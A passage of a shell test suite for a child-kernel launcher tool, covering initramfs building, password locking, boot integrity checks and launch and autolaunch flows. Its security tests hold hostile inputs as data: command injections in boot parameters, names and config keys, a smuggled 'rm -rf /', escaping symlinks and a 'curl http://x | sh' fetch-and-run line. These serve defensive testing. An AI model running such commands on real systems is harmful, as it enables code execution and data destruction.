echo "timeout 0" > "${W}/sysroot/boot/loader/loader.conf"
( export MK_SYSROOT="${W}/sysroot"; _R="${W}/sysroot"; mk_detect_all ) >/dev/null 2>&1; . "${MK_STATE}/detect.env"
eq "hidden sd-boot menu" "${DET_BOOT_MENU}" "hidden"

echo "== minimal child initramfs builder (fake modules)"
if [ "$(id -u)" = 0 ] && command -v xz >/dev/null; then
    KV=9.9.9-mkultratest; MD="/lib/modules/${KV}"
    mkdir -p "${MD}/kernel" "${W}/fbin"
    echo "fake-ext4" > "${W}/ext4.ko"; xz -c "${W}/ext4.ko" > "${MD}/kernel/ext4.ko.xz"; echo "fake-jbd2" > "${MD}/kernel/jbd2.ko"
    : > "${MD}/modules.dep"
    cat > "${W}/fbin/modprobe" <<EOF
#!/bin/sh
# fake: ext4 depends on jbd2; nvme is builtin; others unknown
for a; do m=\$a; done
case "\$m" in ext4) echo "insmod ${MD}/kernel/jbd2.ko"; echo "insmod ${MD}/kernel/ext4.ko.xz" ;; nvme) echo "builtin nvme" ;; *) exit 1 ;; esac
EOF
    cp /bin/sh "${W}/fbin/busybox"; chmod +x "${W}/fbin/modprobe" "${W}/fbin/busybox"
    ( export PATH="${W}/fbin:${PATH}"; CHILD_ROOT_FS=ext4; CHILD_DISK=""; CHILD_INITRD_BUILDER=minimal; mk_build_child_initrd "${KV}" ) > "${W}/cb.out" 2>&1 \
        && ok "builder ran" || bad "builder" "$(tail -3 "${W}/cb.out")"
    img="${MK_STATE}/child/initramfs-${KV}.img"
    python3 - "${img}" <<'PY' && ok "initrd: /init + modules decompressed in dependency order" || bad "initrd content"
import gzip,sys
d=gzip.open(sys.argv[1]).read(); files={}; i=0
while True:
    ns=int(d[i+94:i+102],16); fs=int(d[i+54:i+62],16); n=d[i+110:i+110+ns-1].decode()
    i=i+110+ns; i+=(4-i%4)%4; files[n]=d[i:i+fs]; i+=fs; i+=(4-i%4)%4
    if n=="TRAILER!!!": break
assert b"switch_root" in files["init"] and b"findfs" in files["init"]
assert files["lib/mkmods/ext4.ko"]==b"fake-ext4\n", "xz not decompressed"
assert files["lib/mkmods/order"].decode().split()==["jbd2.ko","ext4.ko"], files["lib/mkmods/order"]
assert "bin/busybox" in files
PY
    rm -rf "${MD}"
else
    echo "  skip (needs root and xz)"
fi

echo "== security: untrusted child filesystem paths"
CR="${W}/childroot"; mkdir -p "${CR}/usr/lib/modules" "${CR}/etc" "${W}/hostdir"
ln -s usr/lib "${CR}/lib"                      # normal usr-merge (relative)
ln -s "${W}/hostdir" "${CR}/etc/evil-abs"      # absolute link to a HOST path
ln -s ../../../../../../.. "${CR}/etc/evil-up" # climbs out
ln -s /lib/modules "${CR}/mods-abs"            # absolute link meant for inside the child
ln -s loop-b "${CR}/loop-a"; ln -s loop-a "${CR}/loop-b"
eq "usr-merge resolves inside"   "$(mk_child_path "${CR}" /lib/modules/1.2.3)" "${CR}/usr/lib/modules/1.2.3"
eq "absolute link stays inside"  "$(mk_child_path "${CR}" /etc/evil-abs/x)" "${CR}${W}/hostdir/x"
eq "dot-dot cannot escape"       "$(mk_child_path "${CR}" /etc/evil-up/etc/passwd)" "${CR}/etc/passwd"
eq "absolute link re-rooted"     "$(mk_child_path "${CR}" /mods-abs/k)" "${CR}/usr/lib/modules/k"
mk_child_path "${CR}" /loop-a/x >/dev/null 2>&1 && bad "symlink loop rejected" || ok "symlink loop rejected"

echo "== security: boot values, child hardening, names"
( HOST_KERNEL_VERSION=6.18.0-mkultra; DET_CMDLINE_BASE='root=UUID=1 rw foo="$(touch '"${W}"'/pwned)"'; BOOT_CMDLINE_BASE=""; _R="${W}/sysroot"
  : > "${W}/sysroot/boot/vmlinuz-6.18.0-mkultra"; : > "${W}/sysroot/boot/initramfs-6.18.0-mkultra.img"; mk_boot_env_write ) >/dev/null 2>&1 \
  && bad "unsafe kernel cmdline rejected" || ok "unsafe kernel cmdline rejected"
[ ! -e "${W}/pwned" ] && [ ! -f "${MK_ETC}/boot.env" ] && ok "nothing written or executed" || bad "nothing written or executed"
mkdir -p "${W}/sysroot/boot"; printf 'CONFIG_SECURITY_LOCKDOWN_LSM=y\nCONFIG_MODULE_SIG_ALL=y\n' > "${W}/sysroot/boot/config-7.7.7-hard"
eq "child lockdown flags" "$( _R="${W}/sysroot"; HOST_KERNEL_VERSION=7.7.7-hard; CHILD_LOCKDOWN=integrity; mk_child_hardening 2>/dev/null)" "lockdown=integrity module.sig_enforce=1"
eq "lockdown off on request" "$( _R="${W}/sysroot"; HOST_KERNEL_VERSION=7.7.7-hard; CHILD_LOCKDOWN=none; mk_child_hardening 2>/dev/null)" ""
( INSTANCE_NAME="a'; touch ${W}/pwned2; '"; mk_launch agent ) >/dev/null 2>&1 && bad "hostile instance name rejected" || ok "hostile instance name rejected"
( mk_devices_resolve "0000:01:00.0';id;'" ) >/dev/null 2>&1 && bad "hostile device string rejected" || ok "hostile device string rejected"
[ ! -e "${W}/pwned2" ] && ok "no injection side effects" || bad "no injection side effects"
grep -q 'chown -h root:root' "${ROOT}/install" && ok "installed tree is re-owned to root" || bad "installed tree ownership"
! grep -n 'chpasswd -R' "${ROOT}/bin/mkultra" | grep -v '#' | grep -q . && ok "no chroot into a used child root" || bad "chpasswd -R on used child root"

echo "== v2.1 review fixes"
( mk_config_set CHILD_CMDLINE_EXTRA $'a\nrm -rf /' ) >/dev/null 2>&1 && bad "newline in a config value refused" || ok "newline in a config value refused"
eq "config still one line per key" "$(grep -c 'rm -rf' "${MKULTRA_CONF}")" "0"
mk_config_get 'x[$(touch '"${W}"'/pwned3)]' >/dev/null 2>&1; [ ! -e "${W}/pwned3" ] && ok "config get rejects odd key names" || bad "config get key injection"
eq "child devices include the child disk" "$(CHILD_ROOT_MODE=disk; CHILD_DISK=/dev/disk/by-id/x; CHILD_DEVICES=0000:01:00.0; mk_child_devices)" "0000:01:00.0 /dev/disk/by-id/x"
eq "initramfs child: no disk added"       "$(CHILD_ROOT_MODE=initramfs; CHILD_DISK=/dev/disk/by-id/x; CHILD_DEVICES=0000:01:00.0; mk_child_devices)" "0000:01:00.0"
eq "hand-typed base is cleaned" "$(BOOT_CMDLINE_BASE='root=UUID=9 rw movablecore=1G mkultra.autolaunch=agent iommu=off'; DET_IOMMU_PARAM='iommu=pt'; MOVABLECORE=8G; MODULE_SIGNING_ENFORCE=false; HOST_CMDLINE_EXTRA=''; mk_boot_cmdline_host)" "root=UUID=9 rw iommu=pt movablecore=8G"
( BOOT_CMDLINE_BASE=""; DET_CMDLINE_BASE=""; mk_boot_cmdline_host ) >/dev/null 2>&1 && bad "no base cmdline is an error" || ok "no base cmdline is an error"
( mk_rm_own_dir / ) >/dev/null 2>&1 && bad "refuses rm of /" || ok "refuses rm of /"
( mk_rm_own_dir /etc ) >/dev/null 2>&1 && bad "refuses rm of /etc" || ok "refuses rm of /etc"
mkdir -p "${W}/mkultra-x/sub"; ( mk_rm_own_dir "${W}/mkultra-x" ) >/dev/null 2>&1; [ ! -e "${W}/mkultra-x" ] && ok "removes its own directory" || bad "removes its own directory"
grep -q 'pipefail' <<< "$("${ROOT}/bin/mkultra" help)" && bad "help prints only the help" || ok "help prints only the help"
grep -q 'autolaunch --reset' <<< "$("${ROOT}/bin/mkultra" help)" && ok "help lists autolaunch --reset" || bad "help lists autolaunch --reset"
# shadow editing without chroot, on a tree with a hostile symlink
SR="${W}/shadowroot"; mkdir -p "${SR}/etc" "${W}/hostetc"; printf 'root::1::::::\nagent:!:1::::::\nbin:*:1::::::\n' > "${SR}/etc/shadow"; chmod 600 "${SR}/etc/shadow"
( mk_child_lock_passwords "${SR}" ) && eq "empty root password is locked" "$(grep -c '^root:!:' "${SR}/etc/shadow")" "1" || bad "lock passwords"
if command -v openssl >/dev/null; then
    printf 'secret' | ( mk_child_set_password "${SR}" ) && grep -q '^root:!:' "${SR}/etc/shadow" && grep -q '^agent:\$6\$' "${SR}/etc/shadow" && grep -q '^bin:\*:' "${SR}/etc/shadow" \
        && ok "password hash written for agent only, root stays locked" || bad "password hash" "$(cat "${SR}/etc/shadow")"
    printf 'secret' | ( mk_child_set_password "${SR}" root ) >/dev/null 2>&1 && bad "root may not have the agent's password" || ok "root may not have the agent's password"
    eq "root is still locked after that" "$(grep -c '^root:!:' "${SR}/etc/shadow")" "1"
    printf 'other' | ( mk_child_set_password "${SR}" root ) && grep -q '^root:\$6\$' "${SR}/etc/shadow" && ok "root gets a password of its own" || bad "root password" "$(cat "${SR}/etc/shadow")"
    printf 'third' | ( mk_child_set_password "${SR}" ) && eq "setting the agent's password locks root again" "$(grep -c '^root:!:' "${SR}/etc/shadow")" "1"
    printf '' | ( mk_child_set_password "${SR}" ) >/dev/null 2>&1 && bad "an empty password is refused" || ok "an empty password is refused"
fi
printf 'root:x:1::::::\n' > "${W}/hostetc/shadow"; rm -f "${SR}/etc/shadow"; ln -s "${W}/hostetc/shadow" "${SR}/etc/shadow"
( mk_child_lock_passwords "${SR}" ) >/dev/null 2>&1; eq "shadow symlink to a host file is not followed" "$(cat "${W}/hostetc/shadow")" "root:x:1::::::"
# boot integrity: changed and missing files are told apart
if [ "$(id -u)" = 0 ]; then
    echo one > "${W}/bf1"; echo two > "${W}/bf2"; mkdir -p "${MK_STATE}"; sha256sum "${W}/bf1" "${W}/bf2" > "${MK_STATE}/boot-baseline.sha256"
    echo changed > "${W}/bf1"; rm -f "${W}/bf2"
    bash "${ROOT}/detection/monitor-boot-integrity.sh" --verify > "${W}/bi.out" 2>&1; eq "boot drift exit code" "$?" "1"
    grep -q "CHANGED  ${W}/bf1" "${W}/bi.out" && grep -q "MISSING  ${W}/bf2" "${W}/bi.out" && ok "changed and missing boot files reported" || bad "boot drift report" "$(cat "${W}/bi.out")"
    rm -f "${MK_STATE}/boot-baseline.sha256"
    bash "${ROOT}/detection/monitor-boot-integrity.sh" --verify >/dev/null 2>&1; eq "no baseline = exit 2" "$?" "2"
    for m in monitor-hardware-isolation monitor-module-loading monitor-sysfs-access monitor-behavioral-anomalies; do
        bash "${ROOT}/detection/${m}.sh" > "${W}/${m}.out" 2>&1 && ok "${m} runs clean on an idle host" || bad "${m}" "$(tail -3 "${W}/${m}.out")"
    done
fi
# filesystem type pinning for child mounts (needs a loop device)
if [ "$(id -u)" = 0 ] && command -v mkfs.ext4 >/dev/null && LD=$(truncate -s 16M "${W}/img" && losetup -f --show "${W}/img" 2>/dev/null); then
    mkfs.ext4 -q -F "${LD}" >/dev/null 2>&1; mkdir -p "${W}/mnt"
    ( mk_child_mount "${LD}" btrfs "${W}/mnt" ) >/dev/null 2>&1 && bad "wrong filesystem type refused" || ok "wrong filesystem type refused"
    mountpoint -q "${W}/mnt" && bad "nothing mounted after refusal" || ok "nothing mounted after refusal"
    if ( mk_child_mount "${LD}" ext4 "${W}/mnt" ro,noexec ) >/dev/null 2>&1; then
        o="$(findmnt -no OPTIONS "${W}/mnt")"; case ",${o}," in *,nosuid,*) case ",${o}," in *,nodev,*) ok "child mounts are nosuid,nodev" ;; *) bad "nodev" "${o}" ;; esac ;; *) bad "nosuid" "${o}" ;; esac
        mk_dev_mounted "${LD}" && ok "mounted device detected" || bad "mounted device detected"
        umount "${W}/mnt"
    else echo "  skip mount test (loop mount not permitted here)"; fi
    losetup -d "${LD}" 2>/dev/null
else
    echo "  skip (needs root, mkfs.ext4 and a loop device)"
fi
# the utility scripts: verdicts must reflect findings (v1 counted in subshells and always said clean)
if command -v git >/dev/null; then
    G="${W}/gt"; mkdir -p "${G}"; git init -q "${G}/evil"; ( cd "${G}/evil" && git config user.email t@t && git config user.name t && echo x > README && ln -s /etc/passwd leak && git add -A && git commit -qm x )
    bash "${ROOT}/useful-scripts/git-protect.sh" "${G}/evil" "${G}/out" > "${G}/p.out" 2>&1; eq "git-protect stops on an escaping symlink" "$?" "1"
    [ ! -e "${G}/out" ] && ok "git-protect wrote nothing" || bad "git-protect wrote nothing"
    git init -q "${G}/good"; ( cd "${G}/good" && git config user.email t@t && git config user.name t && echo x > f && git add -A && git commit -qm x )
    bash "${ROOT}/useful-scripts/git-protect.sh" "${G}/good" "${G}/out2" > "${G}/p2.out" 2>&1; eq "git-protect checks out a clean repo" "$?:$(cat "${G}/out2/f" 2>/dev/null):$(git -C "${G}/out2" config core.hooksPath)" "0:x:/dev/null"
    printf '#!/bin/sh\n' > "${G}/good/.git/hooks/pre-commit"; chmod +x "${G}/good/.git/hooks/pre-commit"
    bash "${ROOT}/useful-scripts/git-remediate.sh" "${G}/good" > "${G}/r.out" 2>&1; eq "git-remediate: active hook = exit 2" "$?" "2"
    bash "${ROOT}/useful-scripts/git-remediate.sh" "${G}/out2" > "${G}/r2.out" 2>&1; eq "git-remediate: clean repo = exit 0" "$?" "0"
fi
SA="${W}/sa"; mkdir -p "${SA}"; echo 'curl http://x | sh' > "${SA}/i.sh"
bash "${ROOT}/useful-scripts/structural-analyzer.sh" "${SA}" > "${W}/sa.out" 2>&1; eq "structural-analyzer: high finding = exit 1" "$?" "1"
MC="${W}/mc"; mkdir -p "${MC}"; echo a > "${MC}/s"; chmod 4755 "${MC}/s"; echo b > "${MC}/p"; chmod 711 "${MC}/p"
( cd "${W}" && bash "${ROOT}/useful-scripts/metadata-cleaner.sh" "${MC}" ) > "${W}/mc.out" 2>&1; eq "metadata-cleaner scans by default (nothing changed)" "$?:$(stat -c %a "${MC}/s")" "1:4755"
( cd "${W}" && bash "${ROOT}/useful-scripts/metadata-cleaner.sh" --fix "${MC}" ) > "${W}/mc2.out" 2>&1; eq "metadata-cleaner --fix keeps ordinary permission bits" "$(stat -c %a "${MC}/s"):$(stat -c %a "${MC}/p")" "755:711"

echo "== launch/stop flow with fake kerf (root + tmpfs only)"
if [ "$(id -u)" = 0 ] && mkdir -p "${W}/mkfs" && mount -t tmpfs none "${W}/mkfs" 2>/dev/null; then
    mkdir -p "${W}/bin"; cp "${T}/fake-kerf" "${W}/bin/kerf"; printf '#!/bin/sh\n' > "${W}/bin/ss"; chmod 755 "${W}/bin/ss"; export PATH="${W}/bin:${PATH}"
    export MK_SYSFS="${W}/mkfs" FAKE_KERF_LOG="${W}/kerf.calls"
    mkdir -p "${MK_SYSFS}/instances"; : > "${W}/k"; : > "${W}/i"
    mk_config_defaults; CHILD_CPUS="4-7"; CHILD_MEMORY="8G"; CHILD_DEVICES=""; CHILD_ROOT_MODE=disk; CHILD_ROOT_PARTUUID=aa-bb
    CHILD_KERNEL_PATH="${W}/k"; CHILD_INITRD_PATH="${W}/i"; INSTANCE_NAME=agent
    ( mk_launch agent ) > "${W}/launch.out" 2>&1 && ok "launch agent" || bad "launch agent" "$(tail -8 "${W}/launch.out" | tr "\n" "~")"
    eq "status active" "$(cat "${MK_SYSFS}/instances/agent/status" 2>/dev/null)" "active"
    eq "kerf sequence" "$(cut -d' ' -f2 "${FAKE_KERF_LOG}" | tr '\n' ' ')" "init create load start "
    grep -q -- "kerf init --cpus=8,10,12,14 --memory=8320MB" "${FAKE_KERF_LOG}" && ok "init uses APIC ids; pool = child memory + headroom" || bad "init args" "$(head -1 "${FAKE_KERF_LOG}")"
    grep -q -- "--cmdline=root=PARTUUID=aa-bb rootfstype=ext4 rw rootwait console=mktty0" "${FAKE_KERF_LOG}" && ok "load cmdline" || bad "load cmdline" "$(grep load "${FAKE_KERF_LOG}")"
    : > "${FAKE_KERF_LOG}"
    ( mk_launch agent ) > "${W}/launch2.out" 2>&1; grep -q 'already running' "${W}/launch2.out" && ok "second launch: already running" || bad "second launch" "$(cat "${W}/launch2.out")"
    ( MK_LAUNCH_FILES=/tmp mk_launch agent ) >/dev/null 2>&1; eq "files for a running child are refused" "$?" 3
    eq "second launch runs no kerf command" "$(wc -l < "${FAKE_KERF_LOG}")" "0"
    ( mk_pool_apply 4-7 8G "" ) > "${W}/pool2.out" 2>&1; grep -q 'pool already holds' "${W}/pool2.out" && ok "pool apply idempotent" || bad "pool idempotent"
    ( mk_pool_covers 4-5 4G ) && ok "pool covers a subset" || bad "pool covers a subset"
    ( mk_pool_covers 4-5 16G ) && bad "pool does not cover more memory" || ok "pool does not cover more memory"
    ( mk_pool_covers 2-5 4G ) && bad "pool does not cover other CPUs" || ok "pool does not cover other CPUs"
    : > "${FAKE_KERF_LOG}"
    mkdir -p "${MK_STATE}/smoke"; : > "${MK_STATE}/smoke/initramfs.img"
    ( SMOKE_CPUS=""; REC_SMOKE_CPUS="1-2"; SMOKE_MEMORY=4G; mk_launch smoke ) > "${W}/smoke.out" 2>&1 && ok "smoke inside an existing pool" || bad "smoke inside pool" "$(tail -4 "${W}/smoke.out")"
    grep -q 'kerf init' "${FAKE_KERF_LOG}" && bad "smoke test leaves the reserved pool alone" "$(cat "${FAKE_KERF_LOG}")" || ok "smoke test leaves the reserved pool alone"
    grep -q -- 'create mkultra-smoke --cpus=8,10 --memory=4GB' "${FAKE_KERF_LOG}" && ok "smoke uses CPUs of the pool" || bad "smoke CPUs" "$(cat "${FAKE_KERF_LOG}")"
    ( mk_instance_stop mkultra-smoke ) >/dev/null 2>&1
    : > "${FAKE_KERF_LOG}"
    ( mk_stop_all ) >/dev/null 2>&1; grep -q 'cpus=none' "${FAKE_KERF_LOG}" && bad "stop without --release keeps the pool" || ok "stop without --release keeps the pool"
    [ -f "${MK_RUN}/pool.env" ] && ok "pool record kept" || bad "pool record kept"
    mkdir -p "${MK_SYSFS}/instances/agent"; echo loaded > "${MK_SYSFS}/instances/agent/status"; echo 7 > "${MK_SYSFS}/instances/agent/id"; : > "${FAKE_KERF_LOG}"
    ( mk_launch agent ) > "${W}/launch3.out" 2>&1 && ok "leftover instance is rebuilt" || bad "leftover instance" "$(tail -4 "${W}/launch3.out")"
    eq "rebuild sequence" "$(cut -d' ' -f2 "${FAKE_KERF_LOG}" | tr '\n' ' ')" "unload delete create load start "
    : > "${FAKE_KERF_LOG}"
    ( mk_stop_all release ) > "${W}/stop.out" 2>&1 && ok "stop --release" || bad "stop" "$(tail -3 "${W}/stop.out")"
    eq "stop sequence" "$(cut -d' ' -f2 "${FAKE_KERF_LOG}" | tr '\n' ' ')" "kill unload delete init "
    grep -q -- "init --cpus=none --memory=none" "${FAKE_KERF_LOG}" && ok "pool returned" || bad "pool returned"
    [ -d "${MK_SYSFS}/instances/agent" ] && bad "instance removed" || ok "instance removed"
    : > "${FAKE_KERF_LOG}"; rm -f "${MK_RUN}/pool.env"
    ( FAKE_FAIL=load mk_launch agent ) > "${W}/fail.out" 2>&1 && bad "load failure detected" || ok "load failure detected"
    grep -q 'kexec_file_load: Invalid argument' "${W}/fail.out" && ok "kerf error surfaced" || bad "kerf error surfaced" "$(cat "${W}/fail.out")"
    [ -d "${MK_SYSFS}/instances/agent" ] && bad "failed instance cleaned up" || ok "failed instance cleaned up"
    ( mk_stop_all release ) >/dev/null 2>&1
    : > "${FAKE_KERF_LOG}"
    ( FAKE_FAIL=start MK_START_WAIT=2 mk_launch agent ) > "${W}/fail3.out" 2>&1 && bad "failed state after start detected" || ok "failed state after start detected"
    [ -d "${MK_SYSFS}/instances/agent" ] && bad "instance that failed to start is removed" || ok "instance that failed to start is removed"
    ( mk_pool_apply 4-7 "lots" "" ) >/dev/null 2>&1 && bad "invalid memory size refused" || ok "invalid memory size refused"
    ( mk_pool_apply "" 8G "" ) >/dev/null 2>&1 && bad "empty CPU list refused" || ok "empty CPU list refused"
    ( CHILD_ROOT_MODE=disk; CHILD_DISK=/dev/disk/by-id/none-such; CHILD_DEVICES=""; mk_devices_resolve "$(mk_child_devices)" ) > "${W}/nodisk.out" 2>&1 && bad "missing child disk refused" || ok "missing child disk refused"
    grep -q 'is not present' "${W}/nodisk.out" && ok "missing child disk explained" || bad "missing child disk explained" "$(cat "${W}/nodisk.out")"
    ( mk_stop_all release ) >/dev/null 2>&1
    eq "device resolve: short PCI + dedupe" "$(mk_devices_resolve '01:00.0 0000:01:00.0 0000:01:00.1')" "0000:01:00.0 0000:01:00.1"
    : > "${FAKE_KERF_LOG}"
    ( FAKE_FAIL=init mk_launch agent ) > "${W}/fail2.out" 2>&1 && bad "init failure detected" || ok "init failure detected"
    [ -f "${MK_RUN}/pool.env" ] && bad "no pool state after failed init" || ok "no pool state after failed init"
    echo "== early reservation keeps devices on the host"
    : > "${FAKE_KERF_LOG}"; rm -f "${MK_RUN}/pool.env"
    ( mk_pool_apply 4-7 8G "" ) >/dev/null 2>&1
    ( mk_pool_apply 4-7 8G "0000:09:00.0" ) > "${W}/noiommu.out" 2>&1 && bad "device without IOMMU refused" || ok "device without IOMMU refused"
    grep -q -- '--devices=0000:09:00.0' "${FAKE_KERF_LOG}" && bad "refused device never reaches kerf" || ok "refused device never reaches kerf"
    ( ALLOW_DEVICES_WITHOUT_IOMMU=true mk_pool_apply 4-7 8G "0000:09:00.0" ) > "${W}/inc.out" 2>&1
    grep -q -- 'init --cpus=8,10,12,14 --memory=8320MB --devices=0000:09:00.0' "${FAKE_KERF_LOG}" && ok "devices added by idempotent re-init" || bad "re-init with devices" "$(cat "${FAKE_KERF_LOG}")"
    eq "no pool re-create" "$(grep -c 'cpus=none' "${FAKE_KERF_LOG}")" "0"
    ( mk_pool_release ) >/dev/null 2>&1
    echo "== autolaunch safety net"
    printf 'CHILD_CPUS="4-7"\nCHILD_MEMORY="8G"\nCHILD_ROOT_PARTUUID="aa-bb"\nCHILD_KERNEL_PATH="%s"\nCHILD_INITRD_PATH="%s"\nAUTOLAUNCH_MAX_FAILURES="2"\nWATCHER_ENABLE="false"\n' "${W}/k" "${W}/i" > "${MKULTRA_CONF}"; chmod 644 "${MKULTRA_CONF}"
    rm -f "${MK_STATE}/autolaunch.failures"
    FAKE_FAIL=load "${ROOT}/bin/mkultra" autolaunch >/dev/null 2>&1; r1=$?
    FAKE_FAIL=load "${ROOT}/bin/mkultra" autolaunch >/dev/null 2>&1; r2=$?
    FAKE_FAIL=load "${ROOT}/bin/mkultra" autolaunch >/dev/null 2>&1; r3=$?
    eq "fail, fail, then pause" "${r1}${r2}${r3}:$(cat "${MK_STATE}/autolaunch.failures")" "110:2"
    grep -q '^skipped' "${MK_RUN}/autolaunch.status" && ok "paused status recorded" || bad "paused status"
    [ -z "$(ls "${MK_SYSFS}/instances")" ] && ok "nothing left running after failures" || bad "leftover instance"
    "${ROOT}/bin/mkultra" autolaunch --reset >/dev/null 2>&1
    "${ROOT}/bin/mkultra" autolaunch >/dev/null 2>&1 && ok "autolaunch succeeds after reset" || bad "autolaunch after reset"
    [ ! -f "${MK_STATE}/autolaunch.failures" ] && ok "success clears counter" || bad "counter cleared"
    "${ROOT}/bin/mkultra" stop --all --release >/dev/null 2>&1
    echo "== autolaunch with resources chosen at boot"
    mkdir -p "${MK_ETC}/presets.d"
    printf 'DESCRIPTION="test"\nCHILD_CPUS="4-5"\nCHILD_MEMORY="4G"\nCHILD_DEVICES=""\n' > "${MK_ETC}/presets.d/small.conf"; chmod 644 "${MK_ETC}/presets.d/small.conf"
    echo "root=UUID=x rw mkultra.autolaunch=agent mkultra.preset=small" > "${W}/cmdline"
    : > "${FAKE_KERF_LOG}"; rm -f "${MK_STATE}/autolaunch.failures"
    MK_PROC_CMDLINE="${W}/cmdline" "${ROOT}/bin/mkultra" autolaunch > "${W}/al1.out" 2>&1 && ok "autolaunch with mkultra.preset=" || bad "autolaunch preset" "$(tail -5 "${W}/al1.out")"
    grep -q -- 'create agent --cpus=8,10 --memory=4GB' "${FAKE_KERF_LOG}" && ok "preset CPUs and memory reach kerf" || bad "preset resources" "$(cat "${FAKE_KERF_LOG}")"
    grep -q 'preset small' "${MK_RUN}/autolaunch.status" && ok "status names the preset" || bad "status names the preset" "$(cat "${MK_RUN}/autolaunch.status")"
    grep -q 'CHILD_CPUS="4-7"' "${MK_CONF}" && ok "saved config unchanged by a boot-time choice" || bad "saved config unchanged"
    "${ROOT}/bin/mkultra" stop --all --release >/dev/null 2>&1
    # "choose at boot" with nobody at a console: the default is used
    echo "root=UUID=x rw mkultra.autolaunch=pick" > "${W}/cmdline"
    : > "${FAKE_KERF_LOG}"; rm -f "${MK_STATE}/autolaunch.failures"
    MK_PICK_TTY=/nonexistent MK_PROC_CMDLINE="${W}/cmdline" "${ROOT}/bin/mkultra" autolaunch > "${W}/pk1.out" 2>&1 \
        && grep -q -- 'create agent --cpus=8,10,12,14 --memory=8GB' "${FAKE_KERF_LOG}" && ok "choose at boot, no console: the saved settings start" || bad "pick default saved" "$(tail -5 "${W}/pk1.out"; cat "${FAKE_KERF_LOG}")"
    "${ROOT}/bin/mkultra" stop --all --release >/dev/null 2>&1; : > "${FAKE_KERF_LOG}"
    BOOT_PICK_DEFAULT=preset:small MK_PICK_TTY=/nonexistent MK_PROC_CMDLINE="${W}/cmdline" "${ROOT}/bin/mkultra" autolaunch > "${W}/pk2.out" 2>&1 \
        && grep -q -- 'create agent --cpus=8,10 --memory=4GB' "${FAKE_KERF_LOG}" && ok "choose at boot: BOOT_PICK_DEFAULT=preset:NAME" || bad "pick default preset" "$(tail -5 "${W}/pk2.out"; cat "${FAKE_KERF_LOG}")"
    "${ROOT}/bin/mkultra" stop --all --release >/dev/null 2>&1; : > "${FAKE_KERF_LOG}"
    BOOT_PICK_DEFAULT=host MK_PICK_TTY=/nonexistent MK_PROC_CMDLINE="${W}/cmdline" "${ROOT}/bin/mkultra" autolaunch > "${W}/pk3.out" 2>&1; r=$?
    eq "choose at boot: host only starts nothing" "${r}:$(wc -l < "${FAKE_KERF_LOG}")" "0:0"
    grep -q '^host only (chosen at boot)' "${MK_RUN}/autolaunch.status" && ok "...and the status says so" || bad "pick host status" "$(cat "${MK_RUN}/autolaunch.status")"
    echo "root=UUID=x rw mkultra.autolaunch=agent mkultra.preset=small mkultra.cpus=6-7 mkultra.memory=6G" > "${W}/cmdline"
    : > "${FAKE_KERF_LOG}"
    MK_PROC_CMDLINE="${W}/cmdline" "${ROOT}/bin/mkultra" autolaunch > "${W}/al2.out" 2>&1
    grep -q -- 'create agent --cpus=12,14 --memory=6GB' "${FAKE_KERF_LOG}" && ok "mkultra.cpus= / mkultra.memory= win over the preset" || bad "cmdline overrides" "$(cat "${FAKE_KERF_LOG}")"
    "${ROOT}/bin/mkultra" stop --all --release >/dev/null 2>&1
    echo "root=UUID=x rw mkultra.autolaunch=agent mkultra.preset=nosuch mkultra.cpus=0-3" > "${W}/cmdline"
    : > "${FAKE_KERF_LOG}"
    MK_PROC_CMDLINE="${W}/cmdline" "${ROOT}/bin/mkultra" autolaunch > "${W}/al3.out" 2>&1 && ok "bad boot parameters fall back to the saved settings" || bad "fallback" "$(tail -5 "${W}/al3.out")"
    grep -q -- 'create agent --cpus=8,10,12,14 --memory=8GB' "${FAKE_KERF_LOG}" && ok "fallback uses CHILD_CPUS / CHILD_MEMORY" || bad "fallback resources" "$(cat "${FAKE_KERF_LOG}")"
    grep -q 'CPU 0 always stays with the host' "${W}/al3.out" && grep -q "no preset 'nosuch'" "${W}/al3.out" && ok "ignored parameters are reported" || bad "ignored parameters reported" "$(cat "${W}/al3.out")"
    "${ROOT}/bin/mkultra" stop --all --release >/dev/null 2>&1
    # run again while the agent is up: left alone, choice reported as not applied
    "${ROOT}/bin/mkultra" launch agent >/dev/null 2>&1
    echo "root=UUID=x rw mkultra.autolaunch=agent mkultra.preset=small" > "${W}/cmdline"; : > "${FAKE_KERF_LOG}"
    MK_PROC_CMDLINE="${W}/cmdline" "${ROOT}/bin/mkultra" autolaunch > "${W}/al4.out" 2>&1
    [ ! -s "${FAKE_KERF_LOG}" ] && grep -q 'already running.*NOT applied' "${MK_RUN}/autolaunch.status" && ok "autolaunch leaves a running agent alone and says the choice was not applied" || bad "running agent" "$(cat "${MK_RUN}/autolaunch.status"; cat "${FAKE_KERF_LOG}")"
    "${ROOT}/bin/mkultra" stop --all --release >/dev/null 2>&1
    # a failed attempt stops only what it started
    mkdir -p "${MK_SYSFS}/instances/other"; echo active > "${MK_SYSFS}/instances/other/status"; echo 9 > "${MK_SYSFS}/instances/other/id"
    rm -f "${MK_STATE}/autolaunch.failures"
    FAKE_FAIL=load MK_PROC_CMDLINE="${W}/cmdline" "${ROOT}/bin/mkultra" autolaunch > "${W}/al5.out" 2>&1
    [ -d "${MK_SYSFS}/instances/other" ] && [ ! -d "${MK_SYSFS}/instances/agent" ] && ok "failed autolaunch leaves instances it did not start" || bad "failure cleanup scope" "$(ls "${MK_SYSFS}/instances"; tail -3 "${W}/al5.out")"
    # the name is taken before this launch gets it: the mark stays the other one's
    echo A > "${MK_RUN}/run-agent"; rm -f "${MK_STATE}/autolaunch.failures"
    FAKE_FAIL=create MK_PROC_CMDLINE="${W}/cmdline" "${ROOT}/bin/mkultra" autolaunch > "${W}/al7.out" 2>&1
    eq "a launch that did not get the name leaves its run mark" "$(cat "${MK_RUN}/run-agent")" "A"
    grep -q 'instance exists' "${W}/al7.out" && ok "...and it failed at the create" || bad "create failure" "$(tail -5 "${W}/al7.out")"
    # another agent takes the name while autolaunch still waits for its own
    cat > "${W}/taken" <<X
#!/bin/bash
mkdir -p "${MK_SYSFS}/instances/agent"; echo active > "${MK_SYSFS}/instances/agent/status"; echo B > "${MK_RUN}/run-agent"; exit 1
X
    chmod 755 "${W}/taken"; rm -f "${MK_STATE}/autolaunch.failures"; sed "s|\"\${SELF}\" launch|\"${W}/taken\" launch|; s|^SELF=.*|&|" "${ROOT}/bin/mkultra" > "${ROOT}/bin/.mkultra-test"
    MK_PROC_CMDLINE="${W}/cmdline" bash "${ROOT}/bin/.mkultra-test" autolaunch > "${W}/al6.out" 2>&1; rm -f "${ROOT}/bin/.mkultra-test"
